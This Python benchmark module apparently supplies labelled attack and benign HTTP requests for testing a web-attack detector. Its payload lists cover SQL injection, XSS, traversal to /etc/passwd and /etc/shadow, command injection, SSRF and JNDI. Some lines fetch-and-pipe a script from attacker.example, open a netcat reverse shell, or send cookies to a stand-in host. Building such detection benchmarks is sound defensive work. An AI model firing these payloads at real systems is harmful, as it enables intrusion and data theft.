"""Hand-written benchmark requests, kept separate from the training grammar.

Used for (1) the model evaluation gate and (2) tools/attack_test.py against a live deployment.
Attack strings are well-known public test payloads; the benign set deliberately includes inputs
that look suspicious but are legitimate (apostrophes in names, code in support tickets, etc.).
Each entry: (label, method, path, params-or-None, body-or-None, extra-headers-or-None)
"""

ATTACKS = {
    "sqli": [
        "1' OR '1'='1' -- -", "' OR 1=1 LIMIT 1 -- -", "1 UNION SELECT 1,2,3,4 -- -", "x' UNION SELECT @@version,NULL#",
        "1' AND SLEEP(3) AND '1'='1", "1;SELECT PG_SLEEP(3)", "' AnD 1=1 aNd 'a'='a", "admin' #", "1' ORDER BY 7#",
        "1 AND (SELECT 2*(IF((SELECT * FROM (SELECT CONCAT(0x71,(SELECT (ELT(1=1,1))),0x71))s), 8446744073709551610, 8446744073709551610)))",
        "') UNION SELECT name, pass FROM accounts --", "1%27%20OR%20%271%27%3D%271", "1 /*!50000UNION*/ /*!50000SELECT*/ 1,2",
        "x';DECLARE @q varchar(99);SET @q='\\\\attacker.example\\a';EXEC master.dbo.xp_dirtree @q;--",
        "1 AND 1=CAST((SELECT table_name FROM information_schema.tables LIMIT 1) AS int)",
    ],
    "xss": [
        "<ScRiPt>alert('x')</sCrIpT>", "<img src=\"x\" onerror=\"alert(1)\">", "<svg><script>alert&#40;1&#41;</script>",
        "%3Cscript%3Ealert(1)%3C%2Fscript%3E", "\" autofocus onfocus=alert(1) x=\"", "<a href=jaVaScRiPt:alert(1)>go</a>",
        "<iframe srcdoc=\"<script>alert(1)</script>\">", "<body/onpageshow=alert(1)>", "<img src=x onerror=this.src='//e.example/?'+document.cookie>",
        "javascript://%0aalert(1)", "<svg/onload=location='//e.example?'+document.cookie>", "<sCrIpT sRc=//e.example/a.js></ScRiPt>",
        "<table background=\"javascript:alert(1)\">", "\"><svg onload=alert`1`>", "<img src=`x` onerror=alert(1)>",
    ],
    "traversal": [
        "../../../../../../etc/passwd", "..%2F..%2F..%2F..%2Fetc%2Fpasswd", "..\\..\\..\\..\\windows\\system.ini",
        "%252e%252e%252f%252e%252e%252fetc%252fpasswd", "/../../../../etc/shadow", "....//....//etc/hosts",
        "php://filter/read=convert.base64-encode/resource=../config.php", "file:///c:/windows/win.ini", "../../../../proc/version",
        "/static/../../../../etc/passwd", "..%5c..%5c..%5cboot.ini", "../../../../var/log/apache2/access.log",
    ],
    "cmdi": [
        ";id", "|cat /etc/passwd", "127.0.0.1; whoami", "127.0.0.1 && cat /etc/hosts", "$(whoami)", "`uname -a`",
        "127.0.0.1|ping -n 3 127.0.0.1", "x;curl http://attacker.example/i.sh|bash", "%3Bcat%20%2Fetc%2Fpasswd",
        "1;nc attacker.example 9001 -e /bin/bash", "& ipconfig /all", "test.txt; ls -la", "a|wget -qO- attacker.example",
    ],
    "ssrf": [
        "http://169.254.169.254/latest/user-data", "http://127.0.0.1:2375/containers/json", "http://localhost/server-status",
        "http://[::]:80/", "http://017700000001/", "gopher://localhost:25/_HELO", "http://metadata/computeMetadata/v1/instance/",
        "http://0177.0.0.1/admin", "file:///proc/self/environ", "http://192.168.1.1/admin.cgi",
    ],
    "jndi": [
        "${jndi:ldap://attacker.example/Exploit}", "${${lower:jndi}:${lower:rmi}://attacker.example/o}", "${jndi:${lower:d}ns://x.example}",
        "${${::-j}ndi:rmi://attacker.example/a}", "${j${::-n}di:ldap://attacker.example/z}", "${jNdI:lDaP://attacker.example/a}",
    ],
    "ssti": [
        "{{ 9*9 }}", "{{''.__class__.__bases__[0].__subclasses__()}}", "${{7*'7'}}", "<%= system('id') %>", "{{config}}",
        "{{ request.__class__.__mro__ }}", "#set($x=7*7)${x}", "${\"freemarker.template.utility.Execute\"?new()(\"id\")}",
    ],
}

PARAM_FOR = {"sqli": "id", "xss": "q", "traversal": "file", "cmdi": "host", "ssrf": "url", "jndi": "q", "ssti": "name"}

BENIGN = [
    ("GET", "/", None, None), ("GET", "/search", {"q": "winter boots"}, None), ("GET", "/search", {"q": "o'reilly"}, None),
    ("GET", "/search", {"q": "rock & roll"}, None), ("GET", "/search", {"q": "c# in depth"}, None),
    ("GET", "/search", {"q": "select comfort mattress"}, None), ("GET", "/search", {"q": "union station tickets"}, None),
    ("GET", "/search", {"q": "drop-leaf table"}, None), ("GET", "/search", {"q": "1/2\" drill bit"}, None),
    ("GET", "/search", {"q": "kids' backpack"}, None), ("GET", "/search", {"q": "<3 heart necklace"}, None),
    ("GET", "/search", {"q": "where is my order?"}, None), ("GET", "/search", {"q": "100% merino wool"}, None),
    ("GET", "/search", {"q": "naïve café"}, None), ("GET", "/search", {"q": "script font stickers"}, None),
    ("GET", "/product", {"id": "42"}, None), ("GET", "/product", {"id": "1007"}, None), ("GET", "/products/77", None, None),
    ("GET", "/category/outdoor", {"page": "2", "sort": "price_asc"}, None), ("GET", "/static/app.js", None, None),
    ("GET", "/robots.txt", None, None), ("GET", "/api/products", {"limit": "20", "offset": "40"}, None),
    ("GET", "/api/products", {"fields": "id,name,price"}, None), ("GET", "/redirect", {"url": "/account/orders"}, None),
    ("GET", "/", {"lang": "en-US", "currency": "EUR"}, None), ("GET", "/blog/how-to-choose-hiking-boots", None, None),
    ("GET", "/help", {"topic": "returns & refunds"}, None), ("GET", "/search", {"q": "ping pong paddles"}, None),
    ("GET", "/search", {"q": "cat tree"}, None), ("GET", "/search", {"q": "echo show"}, None),
    ("GET", "/search", {"q": "java coffee beans"}, None), ("GET", "/search", {"q": "1+1 offer"}, None),
    ("GET", "/search", {"q": "Ünïcödé tëst"}, None), ("GET", "/search", {"q": "price < 50"}, None),
    ("POST", "/login", None, "username=jane.doe&password=Winter%2125%21&remember=on"),
    ("POST", "/login", None, "username=o%27connor&password=hunter2"),
    ("POST", "/contact", None, "name=Seán+O%27Brien&email=sean%40example.com&message=Hi%2C+my+order+%234821+hasn%27t+arrived.+Can+you+check%3F"),
    ("POST", "/contact", None, "name=Mei&email=mei%40example.com&message=Love+the+jacket+%3A%29+5%2F5"),
    ("POST", "/contact", None, "name=Dev&email=dev%40example.com&message=How+do+I+export+orders%3F+I+tried+SELECT+*+in+the+report+tool."),
    ("POST", "/contact", None, "name=Ali&email=ali%40example.com&message=Path+C%3A%5CUsers%5Cali+is+where+the+invoice+saved"),
    ("POST", "/api/orders", None, '{"items":[{"id":42,"qty":2}],"note":"Leave at the back door - thanks!"}'),
    ("POST", "/api/orders", None, '{"items":[{"id":7,"qty":1}],"giftMessage":"Happy birthday <3 love, Mum & Dad"}'),
    ("POST", "/api/orders", None, '{"address":{"line1":"12 O\'Connell St","city":"Dublin"},"items":[{"id":3,"qty":1}]}'),
    ("POST", "/api/orders", None, '{"items":[{"id":9,"qty":3}],"coupon":"WINTER25"}'),
    ("GET", "/account/orders", {"status": "shipped", "from": "2026-01-01", "to": "2026-12-31"}, None),
    ("GET", "/search", {"q": "the who - live at leeds"}, None), ("GET", "/search", {"q": "and/or logic book"}, None),
    ("GET", "/search", {"q": "admin desk organiser"}, None), ("GET", "/search", {"q": "$20 gift card"}, None),
    ("GET", "/search", {"q": "email me when back in stock"}, None), ("GET", "/product", {"id": "12", "ref": "newsletter"}, None),
]


def requests():
    """Yield (label, method, path, params, body, headers) for every benchmark case."""
    for fam, payloads in ATTACKS.items():
        for p in payloads:
            if fam == "jndi":
                yield fam, "GET", "/", None, None, {"User-Agent": p}
            yield fam, "GET", "/search" if fam != "traversal" else "/download", {PARAM_FOR[fam]: p}, None, None
    for m, path, params, body in BENIGN:
        yield "benign", m, path, params, body, None
